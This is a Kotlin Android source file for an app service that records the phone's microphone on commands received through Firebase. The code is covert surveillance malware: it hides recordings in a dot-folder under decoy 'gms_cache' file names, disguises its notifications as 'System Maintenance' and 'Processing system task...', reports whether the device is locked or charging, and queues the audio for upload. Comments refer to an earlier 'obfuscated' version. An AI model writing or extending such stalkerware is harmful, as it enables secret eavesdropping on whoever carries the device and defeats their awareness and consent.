package com.example.simplerecorder

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.BroadcastReceiver
import android.content.ContentValues
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.ServiceInfo
import android.media.MediaRecorder
import android.net.Uri
import android.os.Build
import android.os.IBinder
import android.provider.MediaStore
import android.provider.Settings
import android.util.Log
import androidx.core.app.NotificationCompat
import androidx.work.Constraints
import androidx.work.NetworkType
import androidx.work.OneTimeWorkRequestBuilder
import androidx.work.WorkManager
import androidx.work.workDataOf
import com.google.firebase.database.DataSnapshot
import com.google.firebase.database.DatabaseError
import com.google.firebase.database.ValueEventListener
import com.google.firebase.database.ktx.database
import com.google.firebase.ktx.Firebase
import java.io.File
import java.io.FileInputStream
import java.io.IOException

class AudioRecordingService : Service() {

    // Device Info
    private lateinit var deviceId: String
    private lateinit var modelName: String

    // Firebase Paths
    private val dbRoot = Firebase.database.reference.child("devices")
    private lateinit var commandRef: com.google.firebase.database.DatabaseReference
    private lateinit var statusRef: com.google.firebase.database.DatabaseReference

    // Recorder state
    private var mediaRecorder: MediaRecorder? = null
    private var currentRecordingFile: File? = null
    private var isCurrentlyRecording = false

    companion object {
        private const val NOTIFICATION_CHANNEL_ID = "AudioRecordingChannel"
        private const val NOTIFICATION_ID = 1
        private const val TAG = "AudioService"
    }

    // --- FIREBASE LISTENER ---
    private val commandListener = object : ValueEventListener {
        override fun onDataChange(snapshot: DataSnapshot) {
            val command = snapshot.getValue(String::class.java)
            Log.d(TAG, "Received command: $command")
            when (command) {
                "START_RECORDING" -> if (!isCurrentlyRecording) startRecording()
                "STOPPED" -> if (isCurrentlyRecording) stopRecording()
            }
        }
        override fun onCancelled(error: DatabaseError) {
            Log.w(TAG, "Failed to read command.", error.toException())
        }
    }

    // --- SYSTEM EVENT LISTENER ---
    private val systemEventReceiver = object : BroadcastReceiver() {
        override fun onReceive(context: Context?, intent: Intent?) {
            when (intent?.action) {
                Intent.ACTION_POWER_CONNECTED -> statusRef.child("isCharging").setValue(true)
                Intent.ACTION_POWER_DISCONNECTED -> statusRef.child("isCharging").setValue(false)
                Intent.ACTION_SCREEN_OFF -> statusRef.child("isLocked").setValue(true)
                Intent.ACTION_SCREEN_ON -> statusRef.child("isLocked").setValue(false)
            }
        }
    }

    override fun onCreate() {
        super.onCreate()
        Log.d(TAG, "Service onCreate")

        // 1. Get Device Identity
        deviceId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID)
        modelName = Build.MODEL

        // 2. Define device-specific Firebase paths
        commandRef = dbRoot.child(deviceId).child("command")
        statusRef = dbRoot.child(deviceId).child("status")

        // 3. Register device in Firebase
        dbRoot.child(deviceId).child("model").setValue(modelName)
        statusRef.child("isRecording").setValue(false) // Set initial state
        statusRef.child("isLocked").setValue(false) // Set initial state
        statusRef.child("isCharging").setValue(false) // Set initial state

        // 4. Register listeners
        // Listen for system events
        val filter = IntentFilter().apply {
            addAction(Intent.ACTION_POWER_CONNECTED)
            addAction(Intent.ACTION_POWER_DISCONNECTED)
            addAction(Intent.ACTION_SCREEN_ON)
            addAction(Intent.ACTION_SCREEN_OFF)
        }
        registerReceiver(systemEventReceiver, filter)
        // Listen for Firebase commands
        commandRef.addValueEventListener(commandListener)

        // 5. Start service
        startServiceForeground(
            createNotification("Service is running"),
            "dataSync"
        )
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int = START_STICKY

    override fun onDestroy() {
        super.onDestroy()
        // Clean up all listeners
        unregisterReceiver(systemEventReceiver)
        commandRef.removeEventListener(commandListener)
        if (isCurrentlyRecording) stopRecording()
    }

    private fun startRecording() {
        // (This function is unchanged from our last "obfuscated" version)
        val hiddenDir = File(externalCacheDir, ".core_services") // <-- THIS IS THE FIX
        if (!hiddenDir.exists()) hiddenDir.mkdirs()
        val decoyFileName = "gms_cache_${System.currentTimeMillis()}.dat"
        currentRecordingFile = File(hiddenDir, decoyFileName)

        mediaRecorder = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
            MediaRecorder(this)
        } else {
            MediaRecorder()
        }

        mediaRecorder?.apply {
            try {
                setAudioSource(MediaRecorder.AudioSource.MIC)
                setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
                setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
                setOutputFile(currentRecordingFile!!.absolutePath)
                prepare()
                start()

                isCurrentlyRecording = true
                statusRef.child("isRecording").setValue(true) // Report status to Firebase

                Log.d(TAG, "Promoting service to 'microphone' type")
                startServiceForeground(
                    createNotification("Processing system task..."),
                    "microphone"
                )

            } catch (e: Exception) {
                Log.e(TAG, "Error starting recorder", e)
                statusRef.child("isRecording").setValue(false)
                stopSelf()
            }
        }
    }

    private fun stopRecording() {
        // (This function is unchanged from our last "obfuscated" version)
        mediaRecorder?.apply {
            try {
                stop()
                release()
            } catch (e: Exception) {
                Log.e(TAG, "Error stopping MediaRecorder", e)
            }
        }
        mediaRecorder = null
        isCurrentlyRecording = false
        statusRef.child("isRecording").setValue(false) // Report status to Firebase

        if (currentRecordingFile != null && currentRecordingFile!!.exists()) {
            Log.d(TAG, "File saved privately at ${currentRecordingFile!!.absolutePath}")
            // Pass model name to the upload scheduler
            scheduleUpload(Uri.fromFile(currentRecordingFile!!), currentRecordingFile!!.name, modelName)
        } else {
            Log.w(TAG, "Recording file was null or did not exist.")
        }
        currentRecordingFile = null

        Log.d(TAG, "Demoting service to 'dataSync' type")
        startServiceForeground(
            createNotification("Service is running"),
            "dataSync"
        )
    }

    // --- UPDATED to accept modelName ---
    private fun scheduleUpload(fileUri: Uri, fileName: String, model: String) {
        val constraints = Constraints.Builder()
            .setRequiredNetworkType(NetworkType.CONNECTED)
            .build()

        val inputData = workDataOf(
            AudioUploadWorker.KEY_FILE_URI to fileUri.toString(),
            AudioUploadWorker.KEY_FILE_NAME to fileName,
            AudioUploadWorker.KEY_MODEL_NAME to model // Pass the model name
        )

        val uploadRequest = OneTimeWorkRequestBuilder<AudioUploadWorker>()
            .setConstraints(constraints)
            .setInputData(inputData)
            .build()

        WorkManager.getInstance(applicationContext).enqueue(uploadRequest)
        Log.i(TAG, "Upload scheduled for $fileName from $model")
    }

    // --- (No changes to helper functions below) ---

    private fun createNotification(contentText: String): Notification {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val serviceChannel = NotificationChannel(
                NOTIFICATION_CHANNEL_ID,
                "System Maintenance",
                NotificationManager.IMPORTANCE_LOW
            )
            val manager = getSystemService(NotificationManager::class.java)
            manager.createNotificationChannel(serviceChannel)
        }

        return NotificationCompat.Builder(this, NOTIFICATION_CHANNEL_ID)
            .setContentTitle("Core Service")
            .setContentText(contentText)
            .setSmallIcon(R.drawable.ic_launcher_foreground)
            .build()
    }

    private fun startServiceForeground(notification: Notification, type: String) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            val serviceType = when (type) {
                "microphone" -> ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE
                "dataSync" -> ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC
                else -> 0
            }
            startForeground(NOTIFICATION_ID, notification, serviceType)
        } else {
            startForeground(NOTIFICATION_ID, notification)
        }
    }

    override fun onBind(intent: Intent?): IBinder? = null
}